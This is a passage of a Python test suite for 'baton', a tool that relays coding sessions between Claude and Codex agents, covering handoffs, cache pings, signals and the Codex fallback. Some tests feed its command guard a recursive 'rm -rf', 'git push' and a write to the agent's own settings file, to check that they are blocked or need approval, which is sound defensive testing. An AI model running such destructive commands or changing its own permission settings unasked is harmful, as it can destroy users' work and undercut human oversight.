        self.assertIn("검사를 통과하지 못했다(한 일은 커밋함)", out)
        st = self.state()
        self.assertEqual(([s["switch"] for s in st["segments"]], st["status"]), (["done"], "done"))
        self.assertIn("a.py", set(git(self.repo, "log", "--name-only", "--format=", f"{self.main_sha}..HEAD").splitlines()))

    def test_p3_a_ping_at_a_limit_stops_and_is_remembered(self):
        clock = self.clocked()
        self.set_plan([self.FAR, dict(self.PING, limited=True)])
        e = self.engine(grow=79000)
        e.send("일")
        clock[0] += baton_run.IDLE_TICK
        self.assertIn("Claude 한도 — 더 하지 않는다", e.on_idle())
        self.assertEqual(e.seg()["idle"]["state"], "cold")
        self.assertTrue(e.state()["limited_at"], "maybe_switch never sees a ping: the shadow and the way back must know")

    def test_p3_a_park_at_a_limit_parks_nothing(self):
        clock = self.clocked()
        self.set_plan([self.BIG, dict(HANDOFF_STEP, limited=True)])
        e = self.engine(grow=100000)
        e.send("일")
        clock[0] += baton_run.IDLE_TICK
        self.assertIn("Claude 한도라 인계서를 쓰지 못했다", e.on_idle())
        s = e.seg()
        self.assertEqual((s["switch"], s["idle"]["state"], e.parked()), (None, "cold", False))
        self.assertTrue(e.state()["limited_at"])
        self.assertIsNone(e.back())

    def test_p3_ctrl_c_during_a_park_leaves_nothing_half_parked(self):
        clock = self.clocked()
        self.set_plan([self.BIG])
        e = self.engine(grow=100000)
        e.send("일")
        clock[0] += baton_run.IDLE_TICK

        def interrupt(s):
            raise KeyboardInterrupt
        e._handoff = interrupt
        with self.assertRaises(KeyboardInterrupt):
            e.on_idle()
        self.assertEqual((e.seg()["switch"], e.seg()["idle"]["state"]), (None, "cold"))

    def test_p3_shadow_at_switch_rehearses_when_a_park_opens_a_fresh_session(self):
        clock = self.clocked()
        self.set_plan([self.BIG, HANDOFF_STEP, dict(expect="너는 이 일을 이어받을 후임자다", ctx=1000, text=view_text()),
                       dict(expect="방금 리허설한", ctx=1000)])
        e = self.engine(grow=100000, shadow=True, shadow_at="switch", solo=True)
        e.send("일")
        clock[0] += baton_run.IDLE_TICK
        e.on_idle()
        clock[0] += 7200
        n = e.back()
        self.assertIn("그림자 후임자", n, "review 11-29: one rehearsal per switch")
        self.assertIn("자리 비움 뒤라", n, "re-review L7: not a limit")
        e.send("다음")
        calls = self.calls()
        self.assertEqual(self.resumed(calls[3]), json.loads(rd(e.path))["shadows"][0]["session"], "the shadow's session takes over")

    def test_p3_a_segment_set_far_past_the_optimum_parks_at_once(self):
        clock = self.clocked()
        self.set_plan([self.FAR, HANDOFF_STEP])
        e = self.engine(grow=10 ** 6)  # span 1M: switching early gives nothing up, so no pings first
        e.send("일")
        clock[0] += baton_run.IDLE_TICK
        self.assertIn("인계서를 써 둠", e.on_idle())

    def test_p3_a_lost_session_gets_no_timer(self):
        self.set_plan([dict(ctx=1000), dict(lost=True)])
        e = self.engine()
        e.send("일")
        self.assertIsNotNone(e.idle_wait())
        with self.assertRaises(baton_run.CallFailed):
            e.send("둘")
        self.assertIsNone(e.idle_wait(), "a ping without --resume would open a new session")

    def test_p3_exit_right_after_a_park_writes_no_second_handoff(self):
        self.set_plan([self.BIG, HANDOFF_STEP])
        rc, out, _ = self.chat("일", None, "/exit")
        self.assertEqual((rc, len(self.calls()), self.state()["status"]), (0, 2, "done"), out)

    def test_p3_far_from_the_limit_a_short_call_keeps_the_cache_and_the_session_goes_on(self):
        self.set_plan([self.FAR, self.PING, dict(ctx=76000, expect="다음"), HANDOFF_STEP])
        rc, out, seen = self.chat("일", None, 1800, "다음", "/exit", grow="79000")
        self.assertEqual(rc, 0, out)
        calls, st = self.calls(), self.state()
        a = calls[1]["argv"]
        self.assertTrue(prompt_of(calls[1]).startswith(baton_run.KEEP_WARM), "the keep-warm call")
        self.assertEqual((calls[0]["nudge"], calls[1]["nudge"]), (None, "off"), "the baton Stop hook stays out of a ping")
        self.assertEqual(a[a.index("--max-turns") + 1], "1")
        self.assertEqual(self.resumed(calls[1]), self.resumed(calls[2]))
        self.assertTrue(prompt_of(calls[2]).startswith("다음"), "same session, no opener")
        self.assertEqual(seen[:3], [None, baton_run.IDLE_TICK, baton_run.IDLE_TICK], "the ping refreshed the cache: 55 minutes again")
        w = st["idles"][0]
        self.assertEqual((w["pings"], w["spent"], w["state"]), (1, 0.01, None))
        self.assertEqual(len(st["segments"]), 1)
        self.assertIn("캐시 유지 확인 1번째", out)

    def test_p3_a_ping_that_did_not_hit_the_cache_stops_the_pings(self):
        self.set_plan([self.FAR, dict(self.PING, cost=0.5), HANDOFF_STEP])
        rc, out, seen = self.chat("일", None, "/exit", grow="79000")
        self.assertEqual(rc, 0, out)
        self.assertEqual(seen, [None, baton_run.IDLE_TICK, None], "no timer after a miss")
        self.assertIn("캐시가 살아 있지 않았다", out)

    def test_p3_a_machine_that_slept_through_the_timer_does_nothing(self):
        self.set_plan([self.BIG, HANDOFF_STEP])
        rc, out, seen = self.chat("일", 7200, None, "/exit")
        self.assertEqual((rc, len(self.calls())), (0, 2), out)
        self.assertEqual(seen, [None, baton_run.IDLE_TICK, None])
        self.assertIn("캐시가 이미 식었다", out)

    def test_p3_an_open_approval_question_only_keeps_the_cache(self):
        push = dict(tool="Bash", input=dict(command="git push origin main"))
        self.set_plan([dict(self.BIG, tools=[WRITE("a.py"), push]), self.PING, HANDOFF_STEP])
        rc, out, seen = self.chat("올려", None, "n", "/exit")
        self.assertEqual(rc, 0, out)
        st = self.state()
        self.assertTrue(prompt_of(self.calls()[1]).startswith(baton_run.KEEP_WARM), "near the limit, yet no park mid-question")
        self.assertEqual([s["switch"] for s in st["segments"]], ["done"])
        self.assertEqual(st["approvals"][0]["granted"], False)

    def test_p3_no_timer_without_a_terminal_or_on_codex(self):
        real = sys.stdin
        sys.stdin = io.StringIO()  # not a terminal, also when the suite runs in one
        try:
            with answers("x"):
                self.assertEqual(baton_run.wait_input("› ", 5), "x", "piped input: plain input(), no timer")
        finally:
            sys.stdin = real
        self.set_plan([dict(ctx=1000, limited=True), dict(agent="codex")])
        e = self.engine(grow=10 ** 6)
        e.maybe_switch(e.send("일"))
        e.send("계속")
        self.assertIsNone(e.idle_wait(), "Codex: another cache rule")

    def test_p3_run_mode_writes_the_handoff_before_an_approval_stop(self):
        push = dict(tool="Bash", input=dict(command="git push origin main"))
        self.set_plan([dict(self.BIG, tools=[WRITE("app.py"), push]), HANDOFF_STEP])
        rc, out = self.run_main("run", "--repo", self.repo, "--task", self.task("올려 줘"), "--grow", "1000000")
        st = self.state()
        self.assertEqual(rc, 1, out)
        self.assertTrue(st["status"].startswith("stopped: approval needed") and st["status"].endswith("(handoff written)"), st["status"])
        self.assertEqual(self.committed(), {"app.py", "HANDOFF.md"})
        self.assertEqual([(a["key"], a["granted"]) for a in st["approvals"]], [("Bash:git push origin main", None)])

    # --- P11 ---------------------------------------------------------------------------------------------------------
    def test_p11_the_staged_hook_puts_the_concept_index_into_the_runners_first_prompt(self):
        wr(f"{self.repo}/CONCEPTS.md", CONCEPT_MAP)
        self.set_plan([dict(self.BIG, ctx=200000), dict(HANDOFF_STEP, tools=[WRITE("HANDOFF.md", HANDOFF_OK + "- 저장 슬롯 고치는 중\n")]),
                       dict(ctx=1000)])
        e = self.engine(grow=100)
        e.maybe_switch(e.send("하나"))
        e.send("둘")
        first = prompt_of(self.calls()[2])  # a fresh segment's first message as the runner sends it
        self.assertTrue(first.startswith(baton_run.OPEN_CLAUDE))
        home = f"{self.tmp}/home"
        os.makedirs(home)
        hook = os.path.join(baton_run.PLUGIN_ROOT, "hooks", "handoff-inject.py")  # this repository's own hook
        run_env = baton_run.env(HOME=home, XDG_CACHE_HOME=f"{home}/.cache", CLAUDE_PROJECT_DIR=self.repo,
                                BATON_LOG=f"{home}/runs.jsonl")

        def hook_out(prompt):
            r = subprocess.run([sys.executable, hook], input=json.dumps(dict(prompt=prompt, session_id="s1", cwd=self.repo,
                               hook_event_name="UserPromptSubmit")), cwd=self.repo, env=run_env, capture_output=True, text=True)
            self.assertEqual(r.returncode, 0, r.stderr)
            return ((json.loads(r.stdout) if r.stdout.strip() else {}).get("hookSpecificOutput") or {}).get("additionalContext") or ""
        ctx = hook_out(first)
        self.assertTrue(any(h in ctx for h in baton_run.HEADS), ctx[:200])
        self.assertIn("저장 슬롯 고치는 중", ctx, "the handoff")
        self.assertIn("2. 저장 슬롯", ctx, "the concept index")
        self.assertLess(ctx.index("저장 슬롯 고치는 중"), ctx.index("2. 저장 슬롯"))
        self.assertNotIn("2. 저장 슬롯", hook_out(baton_run.CONTINUE), "once per session")
        self.assertIn("CONCEPTS.md", baton_run.OPEN_CODEX, "Codex has no hook: its opener asks it to look")
        self.assertIn(baton_run.CONCEPTS_HINT, baton_run.TAKEOVER_CODEX)
        self.assertIn("docs/", baton_run.CONCEPTS_HINT, "the stage finds docs/CONCEPTS.md too")

HANGUL = __import__("re").compile("[가-힣]")


class English(Base):
    """P12: with BATON_LANG=en (or an English config or locale) the relay speaks English to the person and to the models,
    and the guard's reasons and advice are English too; Korean stays the default above."""
    LANG = "en"
    HANDOFF_EN = dict(expect="Write the handoff.", ctx=1100, tools=[dict(tool="Write", input=dict(file_path="HANDOFF.md", content=HANDOFF_OK))])

    def tearDown(self):
        baton_run.set_lang("ko")
        super().tearDown()

    def test_run_with_simulated_limit_speaks_english_end_to_end(self):
        self.set_plan([
            dict(expect="Do not commit with git", ctx=1000, text="step 1 done\nRELAY: NEXT step 2 (turns left ~3)"),
            self.HANDOFF_EN,
            dict(agent="codex", expect="Read this repo's HANDOFF.md first", writes={"b.py": "x = 2\n"}, text="step 2 done\nRELAY: NEXT step 3"),
            dict(agent="codex", expect="Rewrite HANDOFF.md to match", writes={"HANDOFF.md": HANDOFF_OK + "- codex\n"}),
            dict(expect="where were we — Go on with the next step.", ctx=1000, text="all done\nRELAY: DONE"),
            self.HANDOFF_EN,
        ])
        rc, out = self.run_main("run", "--repo", self.repo, "--task", self.task("two steps"), "--grow", "100000",
                                "--simulate-limit-after", "1")
        st = self.state()
        self.assertEqual((rc, st["status"], st["totals"]["switches"]), (0, "done", 2), out)
        self.assertEqual([s["switch"] for s in st["segments"]], ["simulated-limit", "back", "done"])
        prompts = [prompt_of(c) for c in self.calls()]
        self.assertEqual([p for p in prompts if HANGUL.search(p)], [], "no Korean in what the models are sent")
        self.assertIsNone(HANGUL.search(out), out)
        self.assertIsNone(HANGUL.search(" ".join(st["notices"])), st["notices"])
        self.assertIn("## Pack", rd(f"{self.repo}/.baton/pack.md"))
        self.assertIsNone(HANGUL.search(rd(f"{self.repo}/.baton/pack.md")))
        self.assertIn(f"run {st['run_id']} · segment 1", rd(f"{self.repo}/.baton/requests.md"))
        self.assertIn("where were we", prompts[4], "the opener keeps a trigger of the baton inject hook")
        self.assertEqual(st["segments"][0]["chunks"][0].get("left"), 3, "(turns left ~N) is read like (남은 턴 약 N)")
        self.assertTrue(all(c.get("argv") for c in self.calls()))

    def test_chat_asks_in_english_and_the_guard_answers_in_english(self):
        self.set_plan([
            dict(ctx=1000, tools=[dict(tool="Bash", input=dict(command="git push origin main"))]),
            dict(expect="The person approved", ctx=1000),
        ])
        e = self.engine(grow=10 ** 6)
        asked, real = [], builtins.input
        builtins.input = lambda prompt="": asked.append(prompt) or "y"
        try:
            with quiet() as out:
                baton_run.turn_loop(e, "ship it", True, lambda e, t: None)
        finally:
            builtins.input = real
        self.assertEqual(asked, ["  Allow it? y this once · a for this whole run · n refuse › "])
        self.assertIn("⏸ approval needed — pushing outward (git push): git push origin main", out.getvalue())
        denial = json.loads(rd(e.denials_path).splitlines()[0])
        self.assertEqual(denial["why"], "pushing outward (git push)", "the guard ran in the child with the run's language")

    def test_guard_reasons_and_inner_work_in_english(self):
        relay_guard.LANG = "en"
        try:
            why = relay_guard.why_blocked("Bash", {"command": "rm -rf build2"}, "/r")
            self.assertEqual(why, "recursive delete (rm -r)")
            self.assertTrue(relay_guard.inner(why), "an English inner reason is turned back, not asked")
            self.assertTrue(relay_guard.inner(relay_guard.why_blocked("Bash", {"command": "git commit --amend -m x"}, "/r")))
            self.assertTrue(relay_guard.inner(relay_guard.why_blocked("Bash", {"command": "git rebase main"}, "/r")))
            self.assertFalse(relay_guard.inner(relay_guard.why_blocked("Bash", {"command": "curl https://example.com"}, "/r")))
            self.assertEqual(relay_guard.why_blocked("Write", {"file_path": "/r/.claude/settings.json"}, "/r"), relay_guard.CFG_WHY[1])
            self.assertTrue(relay_guard.inner("재귀 삭제(rm -r)"), "a reason logged in Korean still counts")
        finally:
            relay_guard.LANG = "ko"

    def test_language_follows_the_repo_rule_and_korean_stays_the_default(self):
        self.set_plan([])
        self.engine()
        self.assertEqual((baton_run.LANG, baton_run.OPEN_CLAUDE, relay_guard.LANG), ("en", "where were we — ", "en"))
        self.assertEqual(baton_run.env()["BATON_LANG"], "en", "child sessions (hooks, guard) get the run's language")
        with mock_env(BATON_LANG="ko"):
            self.engine()
        self.assertEqual((baton_run.LANG, baton_run.OPEN_CLAUDE, relay_guard.LANG), ("ko", "이어서 — ", "ko"))
        self.assertTrue(baton_run.HANDOFF.startswith("인계서 써 줘"), "the Korean texts come back unchanged")

    def test_the_phrases_the_shadow_swaps_are_in_both_languages(self):
        for lang in ("ko", "en"):
            baton_run.set_lang(lang)
            sw = baton_run.SWAPS[lang]
            for part in (sw[0], sw[4]):
                self.assertIn(part, baton_run.SHADOW_ASK, (lang, part))
            for part in (sw[0], sw[2], sw[5]):
                self.assertIn(part, baton_run.SHADOW_CONFIRM, (lang, part))
            self.assertTrue(sw[5].startswith(sw[6]))
            vf = baton_run.VERIFY_FAILED
            self.assertNotIn("{", vf[:12], "the 12-char marker the runner skips on must be fixed text")
            self.assertTrue(vf.format(cmd="c", rc=1, out="o").startswith(vf[:12]), lang)
            self.assertEqual(baton_run.LEFT.findall(baton_run.PROTOCOL.replace("N)", "4)"))[-1:], [("4", "")] if lang == "ko" else [("", "4")],
                             "the protocol's format is what LEFT reads")


class Starting(Base):
    def test_a_merge_in_progress_is_refused_and_kept(self):
        git(self.repo, "checkout", "-q", "-b", "other")
        wr(f"{self.repo}/o.txt", "o\n")
        git(self.repo, "add", "o.txt")
        git(self.repo, "commit", "-q", "-m", "o")
        git(self.repo, "checkout", "-q", "main")
        git(self.repo, "merge", "-q", "--no-commit", "--no-ff", "other")
        rc, out = self.run_main("chat", "--repo", self.repo)
        self.assertEqual(rc, 1)
        self.assertIn("merging", out)
        self.assertIn("finish or abort it first", out)
        self.assertNotIn("--quit", out)  # git suggests it, and it drops the merge
        self.assertEqual(git(self.repo, "symbolic-ref", "--short", "HEAD"), "main")
        git(self.repo, "commit", "-q", "-m", "merged")
        self.assertEqual(len(git(self.repo, "log", "-1", "--format=%p").split()), 2, "still a merge commit")


    def test_run_without_a_readable_task_file_leaves_the_repo_alone(self):
        with open(f"{self.tmp}/euc.md", "wb") as f:
            f.write(b"\xc7\xd1\xb1\xdb\n")
        for p in (f"{self.tmp}/nofile.md", f"{self.tmp}/euc.md", self.tmp):
            rc, out = self.run_main("run", "--repo", self.repo, "--task", p)
            self.assertEqual(rc, 1)
            self.assertIn(p, out)
            self.assertEqual(git(self.repo, "symbolic-ref", "--short", "HEAD"), "main")
            self.assertFalse(os.path.exists(f"{self.repo}/.baton"), "no state of a run that never started")


    def test_a_shadow_reads_a_diff_that_is_not_utf8(self):
        self.set_plan([dict(ctx=1000, tools=[dict(tool="Bash", input=dict(command="printf '\\307\\321\\n' > euc.txt"))]),
                       dict(agent="codex", expect="euc.txt", text=view_text(), usage={}),
                       dict(ctx=1000, text="SHADOW: OK")])
        e = self.engine(grow=10 ** 6, shadow=True)
        e.paragraph(e.send("일"))
        self.assertEqual(e.state()["shadows"][-1]["verdict"], "ok")
        self.assertEqual(self.committed(), {"euc.txt"})


    def test_unreadable_files_do_not_stop_the_run_and_the_persons_is_never_committed(self):
        wr(f"{self.repo}/secret", "s\n")
        os.chmod(f"{self.repo}/secret", 0)
        self.addCleanup(lambda: os.path.exists(f"{self.repo}/secret") and os.chmod(f"{self.repo}/secret", 0o600))
        self.set_plan([dict(ctx0=1000, ctx=1200, tools=[dict(tool="Write", input=dict(file_path="app.py", content="x\n")),
                                                        dict(tool="Bash", input=dict(command="echo a > locked; chmod 000 locked"))]), HANDOFF_STEP])
        e = self.engine()
        t = e.send("일")
        os.chmod(f"{self.repo}/secret", 0o600)  # the person opens it again during the run: still theirs
        with quiet() as out:
            e.maybe_switch(t)
        self.assertEqual(self.committed(), {"app.py", "HANDOFF.md"})
        self.assertIn("커밋하지 않음", out.getvalue())
        self.assertIn("locked", out.getvalue())


    def test_a_git_repo_made_inside_the_repo_is_left_out_and_said_once(self):
        for first in ("", " && git add a && git -c user.name=t -c user.email=t@e.invalid commit -qm a"):  # no commit: git add fails; one: an empty link
            with self.subTest(first=first):
                shutil.rmtree(f"{self.repo}/v", ignore_errors=True)
                name = "real1.py" if first else "real.py"
                wr(f"{self.plan}.pos", "0")
                self.set_plan([dict(ctx0=1000, ctx=1200, tools=[
                    dict(tool="Bash", input=dict(command="mkdir v && cd v && git init -q && echo a > a" + first)),
                    dict(tool="Write", input=dict(file_path=name, content="1\n"))]), dict(HANDOFF_STEP, tools=[]), dict(ctx=1000)])
                wr(f"{self.repo}/HANDOFF.md", HANDOFF_OK)
                e = self.engine()
                with quiet() as out:
                    e.maybe_switch(e.send("일"))
                self.assertEqual(self.committed(), {name})
                self.assertTrue(os.path.exists(f"{self.repo}/v/a"))
                e.send("또")
                with quiet() as again:
                    e._commit(e.seg(), "x")
                self.assertEqual((out.getvalue().count("v/"), again.getvalue()), (1, ""))

    def test_a_closed_terminal_does_not_stop_the_commit_that_leaves_something_out(self):
        class Closed(io.StringIO):
            def write(self, s):
                raise OSError(5, "Input/output error")
        self.set_plan([dict(ctx=1000, tools=[dict(tool="Bash", input=dict(command="mkdir v && git -C v init -q; echo 1 > real.py"))])])
        e = self.engine(grow=10 ** 6)
        e.send("일")
        with contextlib.redirect_stdout(Closed()):
            self.assertEqual(e.salvage(), ["real.py"])

    def test_a_submodule_is_committed_only_when_its_own_head_moved(self):
        git(self.tmp, "init", "-q", "-b", "main", "lib")
        git(f"{self.tmp}/lib", "-c", "user.name=t", "-c", "user.email=t@e.invalid", "commit", "-q", "--allow-empty", "-m", "a")
        git(self.repo, "-c", "protocol.file.allow=always", "submodule", "--quiet", "add", f"{self.tmp}/lib", "sub")
        git(self.repo, "commit", "-q", "-m", "sub")
        commit = "cd sub && git add x && git -c user.name=t -c user.email=t@e.invalid commit -qm x"
        self.set_plan([dict(ctx=1000, tools=[dict(tool="Bash", input=dict(command="echo x > sub/x"))]),
                       dict(ctx=1000, tools=[dict(tool="Bash", input=dict(command=commit))])])
        e = self.engine(grow=10 ** 6)
        e.send("일")
        with quiet() as out:
            self.assertEqual(e._commit(e.seg(), "x"), [])
        self.assertIn("sub", out.getvalue())
        e.send("또")
        self.assertEqual(e._commit(e.seg(), "x"), ["sub"])


    def test_the_merge_line_names_only_a_branch_that_exists(self):
        empty = f"{self.tmp}/empty"
        git(self.tmp, "init", "-q", "-b", "main", empty)
        git(self.repo, "branch", "side")
        for repo, before, line in ((self.repo, ["switch", "-q", "side"], True), (self.repo, ["switch", "-q", "--detach", "main"], False),
                                   (empty, None, False)):
            with self.subTest(before=before):
                if before:
                    git(repo, *before)
                self.set_plan([])
                with answers("/exit"):
                    _, out = self.run_main("chat", "--repo", repo)
                branch = git(repo, "symbolic-ref", "--short", "HEAD")
                self.assertIn(branch, out.splitlines()[-1])
                self.assertEqual(f"git switch side && git merge {branch}" in out, line)
                self.assertEqual("git switch" in out, line, out)
                git(repo, "branch", "-m", f"was-{line}")  # the next run may start in the same second


class Signals(Base):
    """The real process: a closed terminal (SIGHUP) or SIGTERM commits the work and ends the child, like Ctrl-C."""
    WORK = "echo $PPID > ../agent.pid; sleep 20"  # $PPID: the fake claude

    def default_signals():  # a background shell job starts with SIGINT ignored, one under nohup with SIGHUP ignored
        signal.signal(signal.SIGINT, signal.SIG_DFL)
        signal.signal(signal.SIGHUP, signal.SIG_DFL)

    def start(self, *args, setup=default_signals):
        e = dict(os.environ, HOME=self.tmp, PYTHONPYCACHEPREFIX=f"{self.tmp}/pyc")
        p = subprocess.Popen([sys.executable, baton_run.__file__, *args, "--repo", self.repo, "--stage", self.stage], env=e, text=True,
                             stdin=subprocess.PIPE, stdout=subprocess.PIPE, stderr=subprocess.STDOUT, start_new_session=True, preexec_fn=setup)

        def end():
            p.kill()  # nothing to do when it ended
            p.wait()
            p.stdin.close()
            p.stdout.close()
        self.addCleanup(end)
        return p

    def until(self, path):
        end = time.time() + 20
        while not (os.path.exists(path) and rd(path)):
            self.assertLess(time.time(), end, f"no {path}")
            time.sleep(0.05)
        return rd(path).strip()

    def slow_git(self):
        """A git whose commit says it started and then takes a second."""
        real = shutil.which("git")
        # Python, not sh: dash (sh on Ubuntu) unblocks the signals it inherits, which git itself does not
        wr(f"{self.bin}/git", f"#!{sys.executable}\nimport os, sys, time\nif 'commit' in sys.argv:\n    open({self.tmp + '/committing'!r}, 'w').write('x')\n"
                              f"    time.sleep(1)\nos.execv({real!r}, [{real!r}] + sys.argv[1:])\n")
        os.chmod(f"{self.bin}/git", 0o755)

    def subjects(self):
        return git(self.repo, "log", "--format=%s").splitlines()[:-1]

    def test_a_signal_commits_the_work_and_ends_the_child(self):
        for cmd, sig in (("run", signal.SIGHUP), ("run", signal.SIGTERM), ("run", signal.SIGINT), ("chat", signal.SIGHUP), ("chat", signal.SIGTERM)):
            with self.subTest(cmd=cmd, sig=sig):
                git(self.repo, "checkout", "-q", "main")
                git(self.repo, "checkout", "-q", "-b", f"baton/{cmd}-{sig}")  # its own work branch: two runs can start in one second
                for f in (f"{self.plan}.pos", f"{self.tmp}/agent.pid"):
                    if os.path.exists(f):
                        os.remove(f)
                self.set_plan([dict(ctx=1000, tools=[dict(tool="Write", input=dict(file_path="new.py", content="x\n")),
                                                     dict(tool="Bash", input=dict(command=self.WORK))])])
                p = self.start(cmd, *(["--task", self.task("일")] if cmd == "run" else []))
                if cmd == "chat":
                    p.stdin.write("일\n")
                    p.stdin.flush()  # stdin stays open: only the signal can end the chat
                child = int(self.until(f"{self.tmp}/agent.pid"))
                os.kill(p.pid, sig)
                p.wait(timeout=15)
                self.assertEqual(self.state()["status"], "interrupted")
                self.assertEqual(self.committed(), {"new.py"})
                with self.assertRaises(ProcessLookupError):
                    os.kill(child, 0)

    def test_a_second_signal_does_not_cut_the_commit_short(self):
        self.slow_git()
        for sig in (signal.SIGHUP, signal.SIGINT):
            with self.subTest(sig=sig):
                git(self.repo, "checkout", "-q", "main")
                git(self.repo, "checkout", "-q", "-b", f"baton/two-{sig}")
                for f in (f"{self.plan}.pos", f"{self.tmp}/agent.pid", f"{self.tmp}/committing"):
                    if os.path.exists(f):
                        os.remove(f)
                self.set_plan([dict(ctx=1000, tools=[dict(tool="Write", input=dict(file_path="new.py", content="x\n")),
                                                     dict(tool="Bash", input=dict(command=self.WORK))])])
                p = self.start("run", "--task", self.task("일"))
                self.until(f"{self.tmp}/agent.pid")
                os.killpg(p.pid, sig)
                self.until(f"{self.tmp}/committing")
                os.killpg(p.pid, sig)  # the terminal sends it to git too
                p.wait(timeout=15)
                self.assertEqual((self.state()["status"], self.committed()), ("interrupted", {"new.py"}))
                self.assertFalse(os.path.exists(f"{self.repo}/.git/index.lock"))

    def test_a_signal_during_a_normal_commit_waits_for_it(self):
        self.slow_git()
        self.set_plan([dict(ctx=1000, text="RELAY: DONE", tools=[dict(tool="Write", input=dict(file_path="new.py", content="x\n"))]), HANDOFF_STEP])
        p = self.start("run", "--task", self.task("일"))
        self.until(f"{self.tmp}/committing")
        os.killpg(p.pid, signal.SIGTERM)
        p.wait(timeout=15)
        self.assertEqual(self.subjects(), ["baton relay: segment 1 (claude) → done"], "that commit, whole, and no second one")

    def test_nohup_keeps_ignoring_a_hangup(self):
        self.set_plan([dict(ctx=1000, text="RELAY: DONE", tools=[dict(tool="Bash", input=dict(command="echo 1 > ../agent.pid; sleep 1"))]), HANDOFF_STEP])
        p = self.start("run", "--task", self.task("일"), setup=lambda: signal.signal(signal.SIGHUP, signal.SIG_IGN))
        self.until(f"{self.tmp}/agent.pid")
        os.kill(p.pid, signal.SIGHUP)
        self.assertEqual(p.wait(timeout=20), 0)
        self.assertEqual(self.state()["status"], "done")

    def test_a_signal_ends_the_check_command(self):
        self.set_plan([dict(ctx=1000)])
        p = self.start("run", "--task", self.task("일"), "--verify", "echo $$ > ../check.pid; sleep 20; true")
        check = int(self.until(f"{self.tmp}/check.pid"))
        os.kill(p.pid, signal.SIGTERM)
        p.wait(timeout=15)
        for _ in range(40):  # reaped by init, not by us
            try:
                os.kill(check, 0)
            except ProcessLookupError:
                return
            time.sleep(0.05)
        self.fail("the check command is still running")

    def test_after_kill_9_the_next_run_names_the_files_it_will_not_commit(self):
        self.set_plan([dict(ctx=1000, tools=[dict(tool="Write", input=dict(file_path="new.py", content="x\n")),
                                             dict(tool="Bash", input=dict(command="echo $PPID > ../agent.pid; sleep 20"))])])
        p = self.start("run", "--task", self.task("일"))
        child = int(self.until(f"{self.tmp}/agent.pid"))
        p.kill()
        p.wait()
        os.kill(child, signal.SIGKILL)
        with answers("/exit"):
            _, out = self.run_main("chat", "--repo", self.repo)
        line = next(x for x in out.splitlines() if "커밋하지 않음" in x)
        self.assertIn("new.py", line)
        self.assertIn("지난 실행이 갑자기 꺼져서", line)
        self.assertIn("new.py", git(self.repo, "status", "--porcelain"), "never committed as the AI's: it may be the person's")
        with answers("/exit"):  # that chat ended well: the line stays, the guess about a cut-off run goes
            _, out = self.run_main("chat", "--repo", self.repo)
        self.assertIn("new.py", out)
        self.assertNotIn("갑자기", out)


class NoCodex(Base):
    """Codex missing, or there but not usable (not logged in): the relay goes on with Claude, and a passing failure does not count."""
    LIMIT = dict(ctx=1000, limited=True)
    CLAUDE = dict(ctx=1000, text="claude answers")

    def setUp(self):
        super().setUp()
        self.slept, self.real_sleep = [], baton_run.time.sleep
        baton_run.time.sleep = self.slept.append  # the engine's rest and run's 30 s before a retry
        self.addCleanup(setattr, baton_run.time, "sleep", self.real_sleep)

    def rate(self, used, after):
        return {"five_hour": {"utilization": used, "resetsAt": int(time.time()) + after}}

    def agents(self):
        return [c["agent"] for c in self.calls()]

    def chat(self, *says, args=()):
        with answers(*says, "/exit"):
            return self.run_main("chat", "--repo", self.repo, "--grow", "1000000", *args)

    def test_without_codex_it_says_so_and_runs_claude_only(self):
        os.remove(f"{self.bin}/codex")
        self.set_plan([dict(ctx=1000, rate=self.rate(0.91, 100)), HANDOFF_STEP, self.CLAUDE, HANDOFF_STEP])
        with mock_env(PATH=f"{self.bin}:/usr/bin:/bin"):
            rc, out = self.chat("일", "또")
        self.assertEqual((rc, set(self.agents()), self.state()["solo"]), (0, {"claude"}, True))
        self.assertIn("codex가 없어 Claude만 씀", out)
        self.assertIn("claude answers", out)
        self.assertEqual(len(self.slept), 1, "it waited for the window, as --solo does")

    def test_with_codex_nothing_is_said(self):
        self.set_plan([self.CLAUDE, HANDOFF_STEP])
        _, out = self.chat("일")
        self.assertNotIn("Claude만", out)
        self.assertFalse(self.state()["solo"])

    def test_codex_failing_twice_in_a_row_hands_the_same_request_to_claude(self):
        self.set_plan([dict(ctx=1000, tools=[dict(tool="Write", input=dict(file_path="a.py", content="x\n"))]), HANDOFF_STEP,  # --simulate-limit-after 1
                       dict(agent="codex", expect="둘", fail=True), dict(agent="codex", expect="둘 다시", fail=True),
                       dict(self.CLAUDE, expect="둘 다시"), dict(self.CLAUDE, rate=self.rate(0.95, 100)), HANDOFF_STEP])
        rc, out = self.chat("하나", "둘", "둘 다시", "셋", args=("--simulate-limit-after", "1"))
        self.assertEqual((rc, self.agents()), (0, ["claude"] * 2 + ["codex"] * 2 + ["claude"] * 3), "the 95% window later does not go to Codex again")
        self.assertEqual(out.count("다시 말해 주세요"), 1)
        self.assertIn("↻ Claude로 (Codex를 쓸 수 없어 이제부터 Claude만 씀: codex exec failed rc=1", out)
        self.assertEqual(len(self.slept), 1, "no wait for Codex's failure (Claude was open); one for the 95% window")

    def test_one_passing_codex_failure_stays_with_codex(self):
        ok = dict(agent="codex", writes={"b.py": "x\n"})
        self.set_plan([dict(self.LIMIT, rate=self.rate(1, 3600)), dict(ok, fail=True), ok, dict(ok, fail=True), ok,
                       dict(agent="codex", writes={"HANDOFF.md": HANDOFF_OK})])
        rc, out = self.chat("하나", "하나 다시", "둘", "둘 다시")
        self.assertEqual(self.agents(), ["claude"] + ["codex"] * 5, "failures apart from each other are not two in a row")
        self.assertNotIn("Claude만", out)

    def test_codex_down_while_claude_is_limited_rests_until_the_window(self):
        self.set_plan([dict(self.LIMIT, rate=self.rate(1, 3600)), dict(agent="codex", fail=True), dict(agent="codex", fail=True),
                       dict(self.CLAUDE, expect="다시"), HANDOFF_STEP])
        rc, out = self.chat("하나", "다시")
        self.assertEqual((rc, len(self.slept)), (0, 1))
        self.assertTrue(3600 <= self.slept[0] <= 3661, self.slept)
        self.assertIn("Codex는 쓸 수 없음", out)
        self.assertIn("claude answers", out)

    def test_codex_down_and_a_window_past_the_wait_cap_stops_with_the_work_committed(self):
        self.set_plan([dict(self.LIMIT, rate=self.rate(1, 9999), tools=[dict(tool="Write", input=dict(file_path="a.py", content="x\n"))]),
                       dict(agent="codex", fail=True), dict(agent="codex", fail=True)])
        rc, out = self.chat("하나", "다시", args=("--max-wait", "600"))
        self.assertEqual((rc, self.slept), (1, []))
        self.assertIn("Codex는 쓸 수 없다", out)
        self.assertEqual(git(self.repo, "status", "--porcelain"), "")

    def test_run_goes_on_with_claude_after_its_one_retry(self):
